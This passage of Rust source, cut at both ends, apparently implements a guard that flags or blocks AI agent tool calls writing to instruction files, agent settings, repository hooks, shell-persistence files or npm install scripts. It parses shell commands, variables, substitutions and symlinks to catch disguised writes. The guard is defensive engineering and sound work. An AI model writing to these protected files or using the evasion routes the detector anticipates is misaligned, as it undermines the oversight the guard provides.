        '﹐' | '︐' => ",",
        '﹔' | '︔' => ";",
        '﹗' | '︕' => "!",
        '﹙' | '︵' | '⁽' | '₍' => "(",
        '﹚' | '︶' | '⁾' | '₎' => ")",
        '﹛' | '︷' => "{",
        '﹜' | '︸' => "}",
        '﹇' => "[",
        '﹈' => "]",
        '﹟' => "#",
        '﹠' => "&",
        '﹢' | '⁺' | '₊' => "+",
        '﹤' => "<",
        '﹥' => ">",
        '﹦' | '⁼' | '₌' => "=",
        '﹩' => "$",
        '﹪' => "%",
        '﹫' => "@",
        _ => return false,
    };
    out.push_str(s);
    true
}

// -------------------------------------------------------------- policy

#[derive(Debug, Clone)]
pub(super) struct ConfigWritePolicy {
    action: GuardAction,
    builtin: Vec<(Kind, PathPattern)>,
    extra: Vec<PathPattern>,
    allow: Vec<PathPattern>,
}

#[derive(Debug, PartialEq, Eq)]
struct Hit {
    kind: Kind,
    path: String,
}

impl ConfigWritePolicy {
    /// `None` when the guard is off.
    pub fn new(cfg: &ConfigWriteGuardConfig, enabled: bool) -> Option<Self> {
        if !enabled || cfg.action == GuardAction::Off {
            return None;
        }
        let mut builtin = Vec::new();
        for (kind, list) in [
            (Kind::Instruction, INSTRUCTION),
            (Kind::AgentSettings, AGENT_SETTINGS),
            (Kind::RepoHook, REPO_HOOK),
            (Kind::ShellPersistence, SHELL_PERSISTENCE),
            (Kind::PackageExec, PACKAGE_EXEC),
        ] {
            builtin.extend(list.iter().map(|p| (kind, PathPattern::new(p))));
        }
        Some(Self {
            action: cfg.action,
            builtin,
            extra: cfg
                .extra_patterns
                .iter()
                .map(|p| PathPattern::new(p))
                .collect(),
            allow: cfg
                .allow_patterns
                .iter()
                .map(|p| PathPattern::new(p))
                .collect(),
        })
    }

    fn classify(&self, p: &NormPath) -> Option<Kind> {
        // A glob target is allowed when an allow pattern covers its text
        // (wildcards taken literally): `docs-*.yml` allows `docs-*.yml`,
        // not `*.yml`.
        if self.allow.iter().any(|a| a.matches(&p.segs)) {
            return None;
        }
        if p.is_glob() {
            return self.classify_glob(p);
        }
        if let Some((k, _)) = self.builtin.iter().find(|(_, pat)| pat.matches(&p.segs)) {
            return Some(*k);
        }
        self.extra
            .iter()
            .any(|e| e.matches(&p.segs))
            .then_some(Kind::Custom)
    }

    /// A glob target is protected when it could match a protected path.
    fn classify_glob(&self, p: &NormPath) -> Option<Kind> {
        let t = p.gsegs();
        if let Some((k, _)) = self
            .builtin
            .iter()
            .find(|(_, pat)| path_could_match(&pat.gsegs, &t))
        {
            return Some(*k);
        }
        self.extra
            .iter()
            .any(|e| path_could_match(&e.gsegs, &t))
            .then_some(Kind::Custom)
    }

    /// Checks one complete call (`args` parsed, or `None` plus the raw text).
    pub fn check(&self, tool: &str, args: Option<&Value>, raw: &str, out: &mut Vec<Violation>) {
        let mut scan = Scan::new(tool);
        match args {
            Some(v) => scan.value(v, None, scan.write_tool),
            None => {
                let raw = raw.replace("\\n", "\n");
                scan.shell.push(raw.clone());
                scan.texts.push((raw, true));
            }
        }
        let mut fx = Effects {
            targets: std::mem::take(&mut scan.targets),
            ..Default::default()
        };
        for cmd in std::mem::take(&mut scan.shell) {
            shell_writes(&cmd, 0, &mut fx);
        }
        for (text, unified) in &scan.texts {
            diff_paths(text, *unified, &mut fx.targets);
        }
        // Writes through a link the call created land on its target.
        let links: Vec<(NormPath, NormPath)> = fx
            .links
            .iter()
            .filter_map(|(l, t)| Some((normalize_path(l)?, normalize_path(t)?)))
            .collect();
        let mut targets = fx.targets;
        let resolved: Vec<String> = targets
            .iter()
            .take(256)
            .filter_map(|t| resolve_link(&normalize_path(t)?, &links))
            .collect();
        targets.extend(resolved);
        let mut hits: Vec<Hit> = Vec::new();
        let mut push = |h: Hit| {
            if !hits.contains(&h) {
                hits.push(h);
            }
        };
        let mut globs = 0;
        for t in targets.iter().take(256) {
            let Some(p) = normalize_path(t) else { continue };
            if p.is_glob() {
                globs += 1;
                if globs > MAX_GLOB_TARGETS {
                    continue;
                }
            }
            if let Some(kind) = self.classify(&p) {
                push(Hit {
                    kind,
                    path: p.display(),
                });
            } else if p.segs.last().is_some_and(|l| l == "package.json")
                && !self.allow.iter().any(|a| a.matches(&p.segs))
                && scan.texts.iter().any(|(t, _)| adds_install_script(t))
            {
                push(Hit {
                    kind: Kind::PackageScript,
                    path: p.display(),
                });
            }
        }
        for h in hits.into_iter().take(8) {
            out.push(Violation {
                finding: Finding::new(
                    DETECTOR,
                    h.kind.rule(),
                    Category::Other("tool.config_write".into()),
                    Method::Deterministic,
                    h.kind.confidence(),
                )
                .with_evidence(format!("{tool}: {}", h.path)),
                block: self.action == GuardAction::Block,
                critical: false,
            });
        }
    }
}

/// The path `p` would reach through the first link (link path, target)
/// it lies under, displayed; `None` when it is under no link.
fn resolve_link(p: &NormPath, links: &[(NormPath, NormPath)]) -> Option<String> {
    links.iter().find_map(|(l, t)| {
        let under = p.segs.len() >= l.segs.len()
            && p.segs[..l.segs.len()] == l.segs[..]
            && (l.abs == p.abs || !l.abs);
        under.then(|| {
            let mut segs = t.segs.clone();
            segs.extend(p.segs[l.segs.len()..].iter().cloned());
            NormPath { abs: t.abs, segs }.raw()
        })
    })
}

/// True when text adds a `preinstall`/`postinstall` key (JSON/diff form) or
/// sets `scripts.pre|postinstall` (`npm pkg set`).
fn adds_install_script(t: &str) -> bool {
    let l = t.to_lowercase();
    for key in ["preinstall", "postinstall"] {
        for (i, _) in l.match_indices(key) {
            let before = &l[..i];
            let rest = l[i + key.len()..].trim_start_matches(['"', '\\', '\'', ' ', '\t']);
            if rest.starts_with(':') || (before.ends_with("scripts.") && rest.starts_with('=')) {
                return true;
            }
        }
    }
    false
}

// ------------------------------------------------------ argument walking

const WRITE_NAME_PARTS: &[&str] = &[
    "write",
    "edit",
    "creat",
    "append",
    "overwrit",
    "patch",
    "replac",
    "renam",
    "insert",
    "modif",
    "save",
    "apply",
    "touch",
    "upload",
    "copy",
    "move",
    "update_file",
    "set_content",
    "put_file",
    "mv_",
    "_mv",
    "_cp",
    "cp_",
];
const SHELL_NAME_PARTS: &[&str] = &[
    "bash",
    "shell",
    "exec",
    "terminal",
    "command",
    "cmd",
    "powershell",
    "pwsh",
    "zsh",
    "subprocess",
    "system",
    "run_",
    "_run",
    "script",
];
const READ_VERBS: &[&str] = &[
    "view", "read", "cat", "list", "ls", "get", "open", "show", "stat", "exists", "search", "find",
    "grep", "head", "tail",
];
const WRITE_VERBS: &[&str] = &[
    "create",
    "str_replace",
    "insert",
    "write",
    "append",
    "edit",
    "replace",
    "overwrite",
    "patch",
    "move",
    "rename",
    "copy",
    "save",
    "apply_patch",
    "update",
];
const VERB_KEYS: &[&str] = &["command", "action", "operation", "op", "mode"];
const COMMAND_KEYS: &[&str] = &[
    "command",
    "cmd",
    "script",
    "commands",
    "shellcommand",
    "bashcommand",
    "commandline",
    "cmdline",
];
const CONTENT_KEY_PARTS: &[&str] = &[
    "content",
    "text",
    "body",
    "data",
    "patch",
    "diff",
    "message",
    "description",
    "snippet",
    "string",
    "oldstr",
    "newstr",
    "command",
    "cmd",
    "script",
];
const SOURCE_KEY_PARTS: &[&str] = &["old", "src", "source", "from", "origin"];
const PATH_KEY_PARTS: &[&str] = &[
    "path", "file", "dest", "target", "uri", "location", "folder", "dir",
];
const PATH_KEY_EXACT: &[&str] = &["to", "into", "output", "out", "name"];
const PATCH_KEYS: &[&str] = &["patch", "diff", "input", "patchtext", "unifieddiff"];

fn is_write_tool(name: &str) -> bool {
    WRITE_NAME_PARTS.iter().any(|p| name.contains(p))
}

fn is_shell_tool(name: &str) -> bool {
    SHELL_NAME_PARTS.iter().any(|p| name.contains(p))
        || name
            .split(|c: char| !c.is_ascii_alphanumeric())
            .any(|t| t == "sh" || t == "run")
}

fn key_norm(k: &str) -> String {
    k.chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .collect::<String>()
        .to_ascii_lowercase()
}

fn is_path_key(k: &str) -> bool {
    let k = key_norm(k);
    if CONTENT_KEY_PARTS.iter().any(|p| k.contains(p))
        || SOURCE_KEY_PARTS.iter().any(|p| k.contains(p))
    {
        return false;
    }
    PATH_KEY_EXACT.contains(&k.as_str()) || PATH_KEY_PARTS.iter().any(|p| k.contains(p))
}

struct Scan {
    shell_tool: bool,
    write_tool: bool,
    targets: Vec<String>,
    shell: Vec<String>,
    /// (text, unified diffs allowed)
    texts: Vec<(String, bool)>,
}

impl Scan {
    fn new(tool: &str) -> Self {
        let name = tool.to_ascii_lowercase();
        Self {
            shell_tool: is_shell_tool(&name),
            write_tool: is_write_tool(&name),
            targets: Vec::new(),
            shell: Vec::new(),
            texts: Vec::new(),
        }
    }

    /// `key`: the key this value sits under; `write`: paths here are written.
    fn value(&mut self, v: &Value, key: Option<&str>, write: bool) {
        let knorm = key.map(key_norm).unwrap_or_default();
        match v {
            Value::String(s) => {
                let patchy =
                    self.write_tool || self.shell_tool || PATCH_KEYS.contains(&knorm.as_str());
                self.texts.push((s.clone(), patchy));
                let pathish =
                    key.is_some_and(is_path_key) || s.to_ascii_lowercase().starts_with("file:");
                if write && s.len() <= 4096 && !s.contains('\n') && pathish {
                    self.targets.push(s.clone());
                }
                let is_verb = WRITE_VERBS.contains(&s.as_str()) || READ_VERBS.contains(&s.as_str());
                if (COMMAND_KEYS.contains(&knorm.as_str()) || self.shell_tool) && !is_verb {
                    self.shell.push(s.clone());
                }
            }
            Value::Array(a) => {
                if a.iter().all(Value::is_string) && !a.is_empty() {
                    // argv style: one command when under a command key.
                    if COMMAND_KEYS.contains(&knorm.as_str()) || self.shell_tool {
                        self.shell
                            .push(join_argv(a.iter().filter_map(Value::as_str)));
                    }
                }
                for x in a {
                    self.value(x, key, write);
                }
            }
            Value::Object(m) => {
                let verb = VERB_KEYS
                    .iter()
                    .find_map(|k| m.get(*k).and_then(Value::as_str))
                    .map(str::to_ascii_lowercase);
                let write = match verb.as_deref() {
                    Some(v) if READ_VERBS.contains(&v) => false,
                    Some(v) if WRITE_VERBS.contains(&v) => true,
                    _ => write,
                };
                // {"command": "tee", "args": [...]}
                let prog = ["command", "cmd", "program", "executable"]
                    .iter()
                    .find_map(|k| m.get(*k).and_then(Value::as_str));
                let argv = ["args", "argv", "arguments"]
                    .iter()
                    .find_map(|k| m.get(*k).and_then(Value::as_array));
                if let (Some(p), Some(a)) = (prog, argv) {
                    self.shell.push(join_argv(
                        std::iter::once(p).chain(a.iter().filter_map(Value::as_str)),
                    ));
                }
                for (k, x) in m {
                    // A map under a path key: file name -> content.
                    if write && is_path_key(k) {
                        if let Value::Object(files) = x {
                            self.targets.extend(files.keys().cloned());
                        }
                    }
                    self.value(x, Some(k), write);
                }
            }
            _ => {}
        }
    }
}

fn join_argv<'a>(it: impl Iterator<Item = &'a str>) -> String {
    it.map(|w| format!("'{}'", w.replace('\'', "'\\''")))
        .collect::<Vec<_>>()
        .join(" ")
}

// ------------------------------------------------------------------ diffs

fn strip_ab(p: &str) -> &str {
    p.strip_prefix("a/")
        .or_else(|| p.strip_prefix("b/"))
        .unwrap_or(p)
}

/// Paths touched by `apply_patch` / unified / git diffs in `text`.
fn diff_paths(text: &str, unified: bool, out: &mut Vec<String>) {
    for line in text.lines() {
        let t = line.trim();
        if let Some(r) = ["*** Update File:", "*** Add File:", "*** Move to:"]
            .iter()
            .find_map(|p| t.strip_prefix(p))
        {
            out.push(r.trim().to_string());
        } else if !unified {
            continue;
        } else if let Some(r) = t.strip_prefix("+++ ") {
            let r = r.split('\t').next().unwrap_or("").trim();
            if r != "/dev/null" && !r.is_empty() {
                out.push(strip_ab(r).to_string());
            }
        } else if let Some(r) = t.strip_prefix("diff --git ") {
            out.extend(
                r.split_whitespace()
                    .take(2)
                    .map(|p| strip_ab(p).to_string()),
            );
        } else if let Some(r) = t
            .strip_prefix("rename to ")
            .or_else(|| t.strip_prefix("copy to "))
        {
            out.push(r.trim().to_string());
        }
    }
}

// ------------------------------------------------------------- shell

/// What a call does to files, as far as the scanners can tell. Paths are
/// raw (expanded shell words), normalized later.
#[derive(Debug, Default)]
struct Effects {
    /// Written paths.
    targets: Vec<String>,
    /// Links created: (link path, existing target path).
    links: Vec<(String, String)>,
}

/// Links recorded per call.
const MAX_LINKS: usize = 64;

impl Effects {
    /// Records a link (expanded paths, relative to the `cd` directory).
    fn link(&mut self, env: &Env, link: String, target: String) {
        let at = |p: String| match &env.cwd {
            Some(c) if is_relative(&p) => format!("{c}/{p}"),
            _ => p,
        };
        if self.links.len() < MAX_LINKS {
            self.links.push((at(link), at(target)));
        }
    }
}

#[derive(Debug)]
enum Tok {
    Word(String),
    Sep,
    Redir(String),
    Heredoc(String),
}

struct Lexer {
    c: Vec<char>,
    i: usize,
    /// Bodies of `$(...)` / backtick substitutions (scanned as commands).
    subs: Vec<String>,
}

impl Lexer {
    fn new(s: &str) -> Self {
        Self {
            c: s.chars().collect(),
            i: 0,
            subs: Vec::new(),
        }
    }

    /// At `$(` or a backtick: reads the substitution, records its body and
    /// appends its value ([`subst_value`]) to `w`. An unclosed backtick
    /// (PowerShell's escape character) is literal.
    fn substitution(&mut self, w: &mut String) {
        let body: String = if self.c[self.i] == '`' {
            let Some(n) = self.c[self.i + 1..].iter().position(|&c| c == '`') else {
                w.push('`');
                self.i += 1;
                return;
            };
            let b = self.c[self.i + 1..self.i + 1 + n].iter().collect();
            self.i += n + 2;
            b
        } else {
            let end = close_paren(&self.c, self.i + 1);
            let b = self.c[(self.i + 2).min(end)..end].iter().collect();
            self.i = (end + 1).min(self.c.len());
            b
        };
        w.push_str(&subst_value(&body));
        if self.subs.len() < MAX_SUBS {
            self.subs.push(body);
        }
    }

    /// At `${`: appends `${...}` verbatim (expanded with the variables
    /// known at the command, see [`expand`]).
    fn brace_var(&mut self, w: &mut String) {
        let end = close_brace(&self.c, self.i + 1);
        let stop = (end + 1).min(self.c.len());
        w.extend(&self.c[self.i..stop]);
        self.i = stop;
    }

    fn peek(&self) -> Option<char> {
        self.c.get(self.i).copied()
    }

    fn skip_blanks(&mut self) {
        while matches!(self.peek(), Some(' ' | '\t')) {
            self.i += 1;
        }
    }

    /// Reads one word with quotes removed; `None` at an operator/end.
    /// Second value: the word contained a quote.
    fn word(&mut self) -> Option<(String, bool)> {
        let mut w = String::new();
        let (mut any, mut quoted) = (false, false);
        while let Some(ch) = self.peek() {
            let next = self.c.get(self.i + 1).copied();
            match ch {
                '$' if next == Some('(') => {
                    any = true;
                    self.substitution(&mut w);
                }
                '$' if next == Some('{') => {
                    any = true;
                    self.brace_var(&mut w);
                }
                '`' => {
                    any = true;
                    self.substitution(&mut w);
                }
                ' ' | '\t' | '\n' | ';' | '|' | '&' | '(' | ')' | '<' | '>' => break,
                '\'' => {
                    any = true;
                    quoted = true;
                    self.i += 1;
                    while let Some(q) = self.peek() {
                        self.i += 1;
                        if q == '\'' {
                            break;
                        }
                        w.push(q);
                    }
                }
                '"' => {
                    any = true;
                    quoted = true;
                    self.i += 1;
                    while let Some(q) = self.peek() {
                        let next = self.c.get(self.i + 1).copied();
                        match q {
                            '"' => {
                                self.i += 1;
                                break;
                            }
                            '\\' if matches!(next, Some('"' | '\\' | '$' | '`')) => {
                                w.extend(next);
                                self.i += 2;
                            }
                            '$' if next == Some('(') => self.substitution(&mut w),
                            '$' if next == Some('{') => self.brace_var(&mut w),
                            '`' => self.substitution(&mut w),
                            q => {
                                w.push(q);
                                self.i += 1;
                            }
                        }
                    }
                }
                '\\' => {
                    any = true;
                    self.i += 1;
                    match self.peek() {
                        // Line continuation / escaped blank.
                        Some('\n') => self.i += 1,
                        Some(n) if n == ' ' || n == '\t' => {
                            w.push(n);
                            self.i += 1;
                        }
                        // Kept literally: Windows separators normalize later.
                        _ => w.push('\\'),
                    }
                }
                c => {
                    any = true;
                    w.push(c);
                    self.i += 1;
                }
            }
        }
        any.then_some((w, quoted))
    }

    /// Tokens, and the bodies of the command substitutions seen.
    fn tokens(mut self) -> (Vec<Tok>, Vec<String>) {
        let mut toks = Vec::new();
        let mut pending: Vec<String> = Vec::new();
        loop {
            self.skip_blanks();
            let Some(ch) = self.peek() else { break };
            match ch {
                '\n' => {
                    self.i += 1;
                    for delim in std::mem::take(&mut pending) {
                        let mut body = String::new();
                        while self.i < self.c.len() {
                            let start = self.i;
                            while self.peek().is_some_and(|c| c != '\n') {
                                self.i += 1;
                            }
                            let line: String = self.c[start..self.i].iter().collect();
                            self.i += 1;
                            if line.trim() == delim {
                                break;
                            }
                            body.push_str(&line);
                            body.push('\n');
                        }
                        toks.push(Tok::Heredoc(body));
                    }
                    toks.push(Tok::Sep);
                }
                ';' | '|' | '(' | ')' => {
                    self.i += 1;
                    toks.push(Tok::Sep);
                }
                '&' => {
                    self.i += 1;
                    if self.peek() != Some('>') {
                        toks.push(Tok::Sep);
                    }
                }
                '<' => {
                    self.i += 1;
                    if self.peek() == Some('<') {
                        self.i += 1;
                        if self.peek() == Some('<') {
                            self.i += 1; // here-string: `<<< word`
                            self.skip_blanks();
                            self.word();
                        } else {
                            if self.peek() == Some('-') {
                                self.i += 1;
                            }
                            self.skip_blanks();
                            if let Some((d, _)) = self.word() {
                                pending.push(d);
                            }
                        }
                    } else {
                        self.skip_blanks();
                        self.word();
                    }
                }
                '>' => {
                    self.i += 1;
                    if self.peek() == Some('>') {
                        self.i += 1;
                    }
                    if matches!(self.peek(), Some('|')) {
                        self.i += 1;
                    }
                    if self.peek() == Some('&') {
                        self.i += 1;
                        // `>&2` / `>&-`: fd duplication, no file.
                        if matches!(self.peek(), Some(c) if c.is_ascii_digit() || c == '-') {
                            self.word();
                            continue;
                        }
                    }
                    self.skip_blanks();
                    if let Some((t, _)) = self.word() {
                        toks.push(Tok::Redir(t));
                    }
                }
                _ => {
                    let Some((w, quoted)) = self.word() else {
                        self.i += 1;
                        continue;
                    };
                    // `2>file`: the digits are a file descriptor.
                    if !quoted
                        && !w.is_empty()
                        && w.chars().all(|c| c.is_ascii_digit())
                        && self.peek() == Some('>')
                    {
                        continue;
                    }
                    toks.push(Tok::Word(w));
                }
            }
        }
        (toks, self.subs)
    }
}

/// Index of the `)` matching the `(` at `start` (quotes skipped), or the
/// end of `c`.
fn close_paren(c: &[char], start: usize) -> usize {
    let mut depth = 0usize;
    let mut j = start;
    while j < c.len() {
        match c[j] {
            '(' => depth += 1,
            ')' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return j;
                }
            }
            q @ ('\'' | '"') => {
                j += 1;
                while j < c.len() && c[j] != q {
                    if c[j] == '\\' && q == '"' {
                        j += 1;
                    }
                    j += 1;
                }
            }
            '\\' => j += 1,
            _ => {}
        }
        j += 1;
    }
    c.len()
}

/// Index of the `}` matching the `{` at `start`, or the end of `c`.
fn close_brace(c: &[char], start: usize) -> usize {
    let mut depth = 0usize;
    for (j, ch) in c.iter().enumerate().skip(start) {
        match ch {
            '{' => depth += 1,
            '}' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    return j;
                }
            }
            _ => {}
        }
    }
    c.len()
}

/// Value of a command substitution: the working directory / repository
/// paths for the few commands that print them, else [`UNKNOWN`].
fn subst_value(body: &str) -> String {
    let b = body.trim().to_ascii_lowercase();
    let w: Vec<&str> = b.split_whitespace().collect();
    match w.as_slice() {
        ["pwd"] | ["pwd", "-p" | "-l"] | ["get-location"] | ["gl"] => ".".into(),
        ["git", "rev-parse", "--show-toplevel"] => ".".into(),
        ["git", "rev-parse", "--git-dir" | "--git-common-dir" | "--absolute-git-dir"] => {
            ".git".into()
        }
        ["git", "rev-parse", "--git-path", p] => format!(".git/{p}"),
        ["echo", "~" | "$home" | "${home}"] => "~".into(),
        _ => UNKNOWN.to_string(),
    }
}

// ------------------------------------------------------- shell variables

/// Unknown text in a shell target: an unset variable or a command
/// substitution. A segment made only of it stands for any number of
/// segments (`$X/.bashrc` may be `~/.bashrc`); inside a segment it is `*`.
const UNKNOWN: char = '\u{E000}';
/// Longest expanded word; the rest is cut to [`UNKNOWN`].
const MAX_EXPANDED: usize = 8 * 1024;
/// Variables tracked per command line, and their longest value (longer
/// values become [`UNKNOWN`]).
const MAX_VARS: usize = 64;
const MAX_VAR_LEN: usize = 1024;
/// Command substitutions scanned per command line.
const MAX_SUBS: usize = 16;

/// Shell state of one command line: variables assigned so far (names
/// lower-cased: PowerShell and cmd are case-insensitive) and the working
/// directory after `cd` (`None`: where the line started).
#[derive(Debug, Clone, Default)]
struct Env {
    vars: Vec<(String, String)>,
    cwd: Option<String>,
}

fn var_key(name: &str) -> Option<String> {
    let n = name.to_ascii_lowercase();
    let n = ["env:", "script:", "global:", "local:", "private:"]
        .iter()
        .find_map(|p| n.strip_prefix(p))
        .unwrap_or(&n);
    let ok = n.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
        && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
    ok.then(|| n.to_string())
}

impl Env {
    fn set(&mut self, name: &str, value: String) {
        let Some(k) = var_key(name) else { return };
        let value = if value.len() > MAX_VAR_LEN {
            UNKNOWN.to_string()
        } else {
            value
        };
        if let Some(e) = self.vars.iter_mut().find(|(n, _)| *n == k) {
            e.1 = value;
        } else if self.vars.len() < MAX_VARS {
            self.vars.push((k, value));
        }
    }

    /// Value of a variable: assigned earlier in the line, a home / working
    /// directory name, else [`UNKNOWN`].
    fn get(&self, name: &str) -> String {
        let Some(k) = var_key(name) else {
            return UNKNOWN.to_string();
        };
        if let Some((_, v)) = self.vars.iter().find(|(n, _)| *n == k) {
            return v.clone();
        }
        match k.as_str() {
            "home" | "userprofile" | "homepath" => "~".into(),
            "homedrive" => String::new(),
            "pwd" => self.cwd.clone().unwrap_or_else(|| ".".into()),
            _ => UNKNOWN.to_string(),
        }
    }

    /// `cd` to `dir` (expanded).
    fn chdir(&mut self, dir: &str) {
        self.cwd = Some(match &self.cwd {
            Some(c) if is_relative(dir) => format!("{c}/{dir}"),
            _ => dir.to_string(),
        });
    }
}

/// Expands `$X`, `${X}`, `${X:-default}` (and other `${...}` forms),
/// positional/special parameters, PowerShell `$env:X` / `$X` and cmd
/// `%X%` with `env`; unknown values become [`UNKNOWN`]. Command
/// substitutions were already replaced by the lexer.
fn expand(w: &str, env: &Env) -> String {
    if !w.contains(['$', '%']) {
        return w.to_string();
    }
    let c: Vec<char> = w.chars().collect();
    let mut out = String::new();
    let mut i = 0;
    while i < c.len() {
        if out.len() > MAX_EXPANDED {
            out.push(UNKNOWN);
            break;
        }
        let next = c.get(i + 1).copied();
        match c[i] {
            '$' if next == Some('{') => {
                let end = close_brace(&c, i + 1);
                let inner: String = c[(i + 2).min(end)..end].iter().collect();
                out.push_str(&brace_value(&inner, env));
                i = (end + 1).min(c.len());
            }
            '$' if next.is_some_and(|n| n.is_ascii_alphabetic() || n == '_') => {
                let ident_end = |from: usize| {
                    (from..c.len())
                        .find(|&k| !(c[k].is_ascii_alphanumeric() || c[k] == '_'))
                        .unwrap_or(c.len())
                };
                let mut j = ident_end(i + 1);
                let mut name: String = c[i + 1..j].iter().collect();
                // PowerShell scopes: `$env:X`, `$script:X`, ...
                let scope = matches!(
                    name.to_ascii_lowercase().as_str(),
                    "env" | "script" | "global" | "local" | "private"
                );
                if scope && c.get(j) == Some(&':') {
                    let k = ident_end(j + 1);
                    if k > j + 1 {
                        name = c[i + 1..k].iter().collect();
                        j = k;
                    }
                }
                out.push_str(&env.get(&name));
                i = j;
            }
            '$' if next.is_some_and(|n| n.is_ascii_digit() || "@*#?$!-".contains(n)) => {
                out.push(UNKNOWN);
                i += 2;
            }
            '%' => {
                // cmd `%NAME%` (two hex digits are percent-encoding).
                let j = (i + 1..c.len())
                    .find(|&k| !(c[k].is_ascii_alphanumeric() || c[k] == '_'))
                    .unwrap_or(c.len());
                let name: String = c[i + 1..j].iter().collect();
                let hex2 = name.len() == 2 && name.chars().all(|x| x.is_ascii_hexdigit());
                if c.get(j) == Some(&'%') && var_key(&name).is_some() && !hex2 {
                    out.push_str(&env.get(&name));
                    i = j + 1;
                } else {
                    out.push('%');
                    i += 1;
                }
            }
            ch => {
                out.push(ch);
                i += 1;
            }
        }
    }
    out
}

/// Value of `${inner}`.
fn brace_value(inner: &str, env: &Env) -> String {
    let end = inner
        .find(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
        .unwrap_or(inner.len());
    let (name, rest) = inner.split_at(end);
    if name.eq_ignore_ascii_case("env") && rest.starts_with(':') {
        return env.get(&rest[1..]);
    }
    if name.is_empty() {
        return UNKNOWN.to_string();
    }
    // `${X:-d}` / `${X-d}` / `${X:=d}`: X when known; when unknown it may be
    // the default or anything, so unknown either way.
    if rest.is_empty() || [":-", "-", ":=", "="].iter().any(|o| rest.starts_with(o)) {
        return env.get(name);
    }
    UNKNOWN.to_string()
}

fn is_relative(t: &str) -> bool {
    let b = t.as_bytes();
    !(t.starts_with(['/', '\\', '~', UNKNOWN])
        || (b.len() >= 2 && b[1] == b':' && b[0].is_ascii_alphabetic())
        || t.get(..5).is_some_and(|p| p.eq_ignore_ascii_case("file:")))
}

/// Applies a command that only changes the shell state: assignments
/// (`X=v`, `export`/`declare`/`local`/`readonly`/`typeset`, fish/cmd
/// `set`, PowerShell `$x = v`) and `cd`/`pushd`/`Set-Location`. Returns
/// false for any other command.
fn assign(words: &[String], env: &mut Env) -> bool {
    let Some(first) = words.first() else {
        return false;
    };
    let is_assign = |w: &str| {
        w.split_once('=')
            .is_some_and(|(k, _)| var_key(k).is_some() && !k.contains(':'))
    };
    if words.iter().all(|w| is_assign(w)) {
        for w in words {
            let (k, v) = w.split_once('=').unwrap_or_default();
            env.set(k, expand(v, env));
        }
        return true;
    }
    let lower = first.to_ascii_lowercase();
    let rest = &words[1..];
    match lower.as_str() {
        "export" | "declare" | "typeset" | "local" | "readonly" => {
            for w in rest.iter().filter(|w| !w.starts_with('-')) {
                if let Some((k, v)) = w.split_once('=') {
                    env.set(k, expand(v, env));
                }
            }
            true
        }
        "set" => {
            let args: Vec<&String> = rest.iter().filter(|w| !w.starts_with('-')).collect();
            match args.first() {
                // cmd `set NAME=value`.
                Some(a) if a.contains('=') => {
                    let (k, v) = a.split_once('=').unwrap_or_default();
                    env.set(k, expand(v, env));
                }
                // fish `set [-gx] NAME value...`.
                Some(k) if args.len() > 1 => {
                    let v: Vec<String> = args[1..].iter().map(|v| expand(v, env)).collect();
                    env.set(k, v.join(" "));
                }
                _ => {}
            }
            true
        }
        "cd" | "chdir" | "pushd" | "set-location" | "sl" | "push-location" => {
            let dir = rest
                .iter()
                .find(|w| !w.starts_with('-') && !w.eq_ignore_ascii_case("/d"));
            match dir.map(|d| d.as_str()) {
                None => env.cwd = Some("~".into()),
                Some("-") => env.cwd = Some(UNKNOWN.to_string()),
                Some(d) => {
                    let d = expand(d, env);
                    env.chdir(&d);
                }
            }
            true
        }
        "popd" | "pop-location" => {
            env.cwd = None;
            true
        }
        _ if first.starts_with('$') => {
            // PowerShell `$x = value` / `$x=value`.
            let (name, value): (&str, Vec<String>) = if rest.first().is_some_and(|w| w == "=") {
                (&first[1..], rest[1..].to_vec())
            } else if let Some((k, v)) = first[1..].split_once('=') {
                let mut val = vec![v.to_string()];
                val.extend(rest.iter().cloned());
                (k, val)
            } else {
                return false;
            };
            let name = name.trim_start_matches('{').trim_end_matches('}');
            env.set(name, ps_value(&value, env));
            true
        }
        _ => false,
    }
}

/// Value of a PowerShell assignment: `Join-Path A B` joins, anything else
/// is the expanded words.
fn ps_value(words: &[String], env: &Env) -> String {
    if words
        .first()
        .is_some_and(|w| w.eq_ignore_ascii_case("join-path"))
    {
        let parts: Vec<String> = words[1..]
            .iter()
            .filter(|w| !w.starts_with('-'))
            .map(|w| expand(w, env))
            .collect();
        return parts.join("/");
    }
    let v: Vec<String> = words.iter().map(|w| expand(w, env)).collect();
    v.join(" ")
}

const WRAPPERS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "fish",
    "ash",
    "busybox",
    "eval",
    "sudo",
    "doas",
    "su",
    "env",
    "xargs",
    "nohup",
    "timeout",
    "time",
    "exec",
    "command",
    "nice",
    "ionice",
    "stdbuf",
    "setsid",
    "watch",
    "cmd",
    "powershell",
    "pwsh",
    "builtin",
];
const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh", "fish", "ash", "busybox"];
const INTERPRETERS: &[&str] = &[
    "python", "python3", "node", "ruby", "perl", "php", "deno", "bun",
];
const PS_WRITERS: &[&str] = &[
    "set-content",
    "add-content",
    "out-file",
    "new-item",
    "clear-content",
    "tee-object",
    "export-csv",
    "set-itemproperty",
];

fn basename(p: &str) -> String {
    let p = p.replace('\\', "/");
    let b = p.rsplit('/').next().unwrap_or("").to_ascii_lowercase();
    b.strip_suffix(".exe").map(str::to_string).unwrap_or(b)
}

fn non_flags(words: &[String]) -> Vec<&String> {
    words.iter().filter(|w| !w.starts_with('-')).collect()
}

/// Expands one level of `{a,b}` lists (bounded).
fn expand_braces(w: &str) -> Vec<String> {
    let mut acc = vec![w.to_string()];
    for _ in 0..3 {
        let mut next = Vec::new();
        let mut changed = false;
        for s in &acc {
            match (s.find('{'), s.find('}')) {
                (Some(a), Some(b)) if a < b && s[a..b].contains(',') && next.len() < 32 => {
                    changed = true;
                    for alt in s[a + 1..b].split(',') {
                        next.push(format!("{}{}{}", &s[..a], alt, &s[b + 1..]));
                    }
                }
                _ => next.push(s.clone()),
            }
        }
        acc = next;
        if !changed {
            break;
        }
    }
    acc
}

/// Expands a target word with `env` and records it.
fn push_target(fx: &mut Effects, env: &Env, t: &str) {
    push_expanded(fx, env, &expand(t, env));
}

/// Records an expanded target (relative to the `cd` directory, braces
/// expanded).
fn push_expanded(fx: &mut Effects, env: &Env, t: &str) {
